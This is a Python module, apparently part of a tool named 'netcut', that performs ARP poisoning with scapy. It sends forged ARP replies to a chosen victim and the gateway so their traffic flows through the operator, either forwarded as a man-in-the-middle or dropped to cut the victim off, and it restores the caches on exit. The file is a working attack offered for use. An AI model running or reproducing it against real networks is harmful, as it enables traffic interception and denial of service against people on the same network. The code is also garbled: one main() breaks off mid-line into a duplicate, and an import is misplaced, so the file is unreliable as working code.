
"""ARP poisoning: make a victim and the gateway talk through us."""
from .forward import Forwarding
from __future__ import annotations

import ipaddress
import signal
import sys
import time

from scapy.all import ARP, Ether, sendp

from .netinfo import discover
from .scan import require_root, resolve_mac

INTERVAL = 1.5
RESTORE_ROUNDS = 5


def spoof(net, dst_mac: str, dst_ip, claimed_ip) -> None:
    """Tell dst_ip that claimed_ip lives at our MAC."""
    frame = Ether(src=net.mac, dst=dst_mac) / ARP(
        op=2,
        hwsrc=net.mac,
        psrc=str(claimed_ip),
        hwdst=dst_mac,
        pdst=str(dst_ip),
    )
    sendp(frame, iface=net.iface, verbose=False)


def restore(net, dst_mac: str, dst_ip, claimed_ip, claimed_mac: str) -> None:
    """Tell dst_ip the truth, a few times, so the cache heals."""
    frame = Ether(src=claimed_mac, dst=dst_mac) / ARP(
        op=2,
        hwsrc=claimed_mac,
        psrc=str(claimed_ip),
        hwdst=dst_mac,
        pdst=str(dst_ip),
    )
    for _ in range(RESTORE_ROUNDS):
        sendp(frame, iface=net.iface, verbose=False)
        time.sleep(0.2)


def main() -> None:
    require_root()
    if len(sys.argv) not in (2, 3):
        sys.exit("usage: sudo .venv/bin/python -m netcut.spoof <victim-ip> [forward]")
    net = discover()
    victim_ip = ipaddress.IPv4Address(sys.argv[1])

    victim_mac = resolve_mac(victim_ip, net.iface)
    if victim_mac is None:
        sys.exit(f"no ARP reply from {victim_ip} - is it awake and on this subnet?")
    gw_mac = resolve_mac(net.gateway, net.iface)
    if gw_mac is None:
        sys.exit(f"cannot resolve gateway {net.gateway}")
    if victim_mac == gw_mac:
        sys.exit("that is the gateway itself")

    print(f"victdef main() -> None:
    require_root()
    if len(sys.argv) not in (2, 3):
        sys.exit("usage: sudo .venv/bin/python -m netcut.spoof <victim-ip> [forward]")
    forward = len(sys.argv) == 3
    net = discover()
    victim_ip = ipaddress.IPv4Address(sys.argv[1])

    victim_mac = resolve_mac(victim_ip, net.iface)
    if victim_mac is None:
        sys.exit(f"no ARP reply from {victim_ip} - is it awake and on this subnet?")
    gw_mac = resolve_mac(net.gateway, net.iface)
    if gw_mac is None:
        sys.exit(f"cannot resolve gateway {net.gateway}")
    if victim_mac == gw_mac:
        sys.exit("that is the gateway itself")

    forwarding = Forwarding()

    print(f"victim  : {victim_ip} ({victim_mac})")
    print(f"gateway : {net.gateway} ({gw_mac})")
    print(f"we are  : {net.mac} on {net.iface}")
    print(f"forward : {'on' if forward else 'off (victim will lose internet)'}")
    print("poisoning - Ctrl-C to stop and restore\n")

    def _stop(*_):
        raise KeyboardInterrupt

    signal.signal(signal.SIGTERM, _stop)

    if forward:
        forwarding.enable()

    try:
        while True:
            spoof(net, victim_mac, victim_ip, net.gateway)
            spoof(net, gw_mac, net.gateway, victim_ip)
            time.sleep(INTERVAL)
    except KeyboardInterrupt:
        print("\nrestoring...")
    finally:
        restore(net, victim_mac, victim_ip, net.gateway, gw_mac)
        restore(net, gw_mac, net.gateway, victim_ip, victim_mac)
        if forward:
            forwarding.disable()
        print("done")
